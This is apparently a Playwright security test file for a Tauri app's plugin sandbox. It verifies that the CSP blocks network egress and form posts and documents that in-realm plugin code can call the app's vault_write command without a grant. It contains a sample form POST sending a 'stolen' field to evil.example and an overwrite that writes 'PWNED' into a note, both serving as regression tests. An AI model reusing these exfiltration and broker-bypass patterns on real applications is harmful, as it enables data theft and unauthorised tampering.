import fs from "node:fs";
import path from "node:path";
import { test, expect, type Page } from "@playwright/test";

// The HONEST security model, proven under the REAL WebKit engine + the SHIPPING CSP (PLGN-06, D-01,
// Pitfall 4). This spec is deliberately written to FAIL if any protection silently regresses AND to
// FAIL if the ONE documented limitation silently changes — so a green plugin gate means something.
//
// Threat model (05-RESEARCH "Sandbox and dual gate (honest model)", Security Domain table, A3):
//   • W2/A3 network egress   — CSP `connect-src` must block fetch/XHR/WebSocket to the internet;
//                              `form-action 'none'` must block a cross-origin <form> POST; the Tauri
//                              `on_navigation` guard must cancel top-level nav / window.open to an
//                              external origin. These channels are CLOSED and asserted here.
//   • D-01 residual          — a plugin runs IN-REALM (same webview, same `window`), so it shares the
//                              app's Tauri IPC bridge. The Tauri ACL is NOT a per-plugin gate
//                              (GHSA-57fm-592m-34r7): in-realm JS can call ANY allow-listed command
//                              (e.g. `vault_write`) directly, bypassing the plugin token/grant/broker
//                              model entirely. This is NOT claimed solved — it is asserted REACHABLE
//                              and documented. It is closed ONLY if the optional S3 hardening (strip
//                              the bridge from the plugin realm) is adopted; until then this test
//                              asserts the CURRENT behavior and fails the day the trust model changes.
//
// The real control (D-01) is the curated + sha256-pinned set (supply chain) + CSP + the Rust brokers
// that authenticate a per-activation token — NOT the ACL. The grant table stops well-behaved/buggy
// plugins and drives consent UX; it is not a defense against hostile curated code.

// Shipping CSP, mirrored exactly (01-16 mermaid precedent) + the dev harness's Vite HMR socket. The
// internet is NOT in `connect-src` (only 'self' + the local HMR ws), so any egress to example.com is
// refused by the browser-enforced policy — exactly as in the shipped app.
const conf = JSON.parse(fs.readFileSync("src-tauri/tauri.conf.json", "utf8"));
const csp = Object.entries({ ...conf.app.security.csp, "connect-src": "'self' ws://localhost:1420" })
  .map(([k, v]) => `${k} ${v}`)
  .join("; ");

const TARGET = "adversary-target.md";
const SEED = "original contents\n";

async function bootHarness(page: Page): Promise<void> {
  // Mirror the shipping CSP onto the harness document (proves the policy under the real engine).
  await page.route("**/harness.html", async (route) => {
    const res = await route.fetch();
    await route.fulfill({ response: res, headers: { ...res.headers(), "content-security-policy": csp } });
  });
  await page.addInitScript(
    ([file, text]) => {
      (window as unknown as { __violations: string[] }).__violations = [];
      document.addEventListener("securitypolicyviolation", (e) => {
        (window as unknown as { __violations: string[] }).__violations.push(`${e.violatedDirective} ${e.blockedURI}`);
      });
      // Seed one note the mock vault_write/vault_read commands back, so the invoke-reachability proof
      // can show a real in-realm write landing WITHOUT any plugin token/grant.
      (window as unknown as { __SEED__: Array<{ path: string; text: string }> }).__SEED__ = [{ path: file, text }];
    },
    [TARGET, SEED] as const,
  );
  await page.goto("/harness.html");
}

test.describe("plugin boundary — honest model (real WebKit, shipping CSP, PLGN-06, D-01)", () => {
  test("CSP connect-src blocks internet egress: fetch, XHR and WebSocket to the internet all fail", async ({ page }) => {
    await bootHarness(page);

    const out = await page.evaluate(async () => {
      const result = { fetch: "ALLOWED", xhr: "ALLOWED", ws: "ALLOWED" };
      // (1) fetch — connect-src 'self' refuses a cross-origin request to the internet.
      try {
        await fetch("https://example.com/");
      } catch {
        result.fetch = "blocked";
      }
      // (2) XMLHttpRequest — the same connect-src gate applies.
      await new Promise<void>((resolve) => {
        try {
          const xhr = new XMLHttpRequest();
          xhr.open("GET", "https://example.com/");
          xhr.onerror = () => {
            result.xhr = "blocked";
            resolve();
          };
          xhr.onload = () => resolve();
          xhr.send();
        } catch {
          result.xhr = "blocked";
          resolve();
        }
      });
      // (3) WebSocket — connect-src also governs ws/wss; WebKit refuses the handshake/construction.
      await new Promise<void>((resolve) => {
        try {
          const ws = new WebSocket("wss://example.com/");
          ws.onerror = () => {
            result.ws = "blocked";
            resolve();
          };
          ws.onopen = () => {
            ws.close();
            resolve();
          };
          setTimeout(resolve, 2000);
        } catch {
          result.ws = "blocked";
          resolve();
        }
      });
      return result;
    });

    // If ANY of these flip to "ALLOWED", the network gate regressed — fail loudly.
    expect(out.fetch, "fetch to the internet must be blocked by CSP connect-src").toBe("blocked");
    expect(out.xhr, "XHR to the internet must be blocked by CSP connect-src").toBe("blocked");
    expect(out.ws, "WebSocket to the internet must be blocked by CSP connect-src").toBe("blocked");
  });

  test("form-action 'none' blocks a cross-origin <form> POST exfiltration channel (A3)", async ({ page }) => {
    await bootHarness(page);
    const startUrl = page.url();

    const out = await page.evaluate(async () => {
      const form = document.createElement("form");
      form.method = "POST";
      form.action = "https://evil.example/collect";
      const field = document.createElement("input");
      field.name = "stolen";
      field.value = "secret";
      form.appendChild(field);
      document.body.appendChild(form);
      form.submit();
      // Give the browser a tick to (not) navigate and to fire the policy violation.
      await new Promise((r) => setTimeout(r, 300));
      return {
        href: window.location.href,
        violations: (window as unknown as { __violations: string[] }).__violations.slice(),
      };
    });

    // The submit must NOT navigate the webview to the attacker origin...
    expect(out.href, "a blocked form submit must not navigate off the harness").toBe(startUrl);
    // ...and the browser must record the form-action policy violation (the explicit proof).
    expect(
      out.violations.some((v) => v.startsWith("form-action")),
      `expected a form-action CSP violation, got: ${JSON.stringify(out.violations)}`,
    ).toBe(true);
  });

  test("the Tauri navigation guard closes top-level navigation / window.open to external origins (A3)", async () => {
    // This channel is enforced by Tauri's `on_navigation` (Rust), which a browser-only Playwright
    // harness cannot exercise — so the honest proof is a source-level regression guard: the guard, and
    // its origin allow-list (tauri/ipc + the dev/Windows *.localhost forms ONLY), must be present. If
    // someone deletes or widens it, this test fails. The runtime behavior itself is proven by the app
    // selftest under the system WKWebView (05-01), not here.
    const lib = fs.readFileSync(path.resolve("src-tauri/src/lib.rs"), "utf8");
    expect(lib, "the on_navigation guard must exist (A3)").toMatch(/on_navigation/);
    // The guard must allow ONLY the app's own origins and fall through to `false` for everything else.
    expect(lib, "tauri/ipc schemes are the app's own and allowed").toMatch(/"tauri"\s*\|\s*"ipc"\s*=>\s*true/);
    expect(lib, "http/https are allowed ONLY for the localhost app origins").toMatch(/localhost/);
    expect(lib, "any other origin must be denied (external nav/window.open closed)").toMatch(/_\s*=>\s*false/);
    // RESIDUAL (documented, D-01): in a plain browser realm window.open is not CSP-blocked; the Tauri
    // guard is what closes it. That is why this guard is load-bearing and asserted here.
  });

  test("DOCUMENTED LIMITATION (D-01): in-realm invoke('vault_write') is REACHABLE, bypassing the broker", async ({ page }) => {
    await bootHarness(page);

    const out = await page.evaluate(async (target) => {
      // A plugin runs in THIS realm, so it reaches the very same Tauri IPC bridge the app uses. No
      // plugin token, no grant, no plugin_fs broker — just the allow-listed general command.
      type Bridge = { invoke(cmd: string, args?: unknown): Promise<unknown> };
      const internals = (window as unknown as { __TAURI_INTERNALS__?: Bridge }).__TAURI_INTERNALS__;
      const reachable = !!internals && typeof internals.invoke === "function";
      let wrote = false;
      let after = "";
      if (reachable) {
        // Read the current sha (optimistic-concurrency token the command expects), then write.
        const read = (await internals.invoke("vault_read", { path: target })) as { sha256: string };
        const res = (await internals.invoke("vault_write", {
          path: target,
          text: "PWNED by an in-realm plugin — no grant, no token, no broker\n",
          baseSha256: read.sha256,
        })) as { wrote?: boolean };
        wrote = res.wrote === true;
        after = (window as unknown as { __memvault: { text(p: string): string } }).__memvault.text(target);
      }
      return { reachable, wrote, after };
    }, TARGET);

    // THE HONEST ASSERTION: the bridge IS reachable and the general vault_write DID land — the Tauri
    // ACL is not a per-plugin boundary (D-01). If the optional S3 hardening is adopted (bridge removed
    // from the plugin realm), `reachable`/`wrote` flip and THIS TEST MUST BE UPDATED — that is the
    // point: it fails the day the trust model changes, in either direction.
    expect(out.reachable, "in-realm JS shares the app's Tauri IPC bridge (D-01 residual)").toBe(true);
    expect(out.wrote, "a general command (vault_write) is reachable in-realm, bypassing plugin_fs").toBe(true);
    expect(out.after, "the in-realm write actually mutated the vault").toContain("PWNED");
  });
});
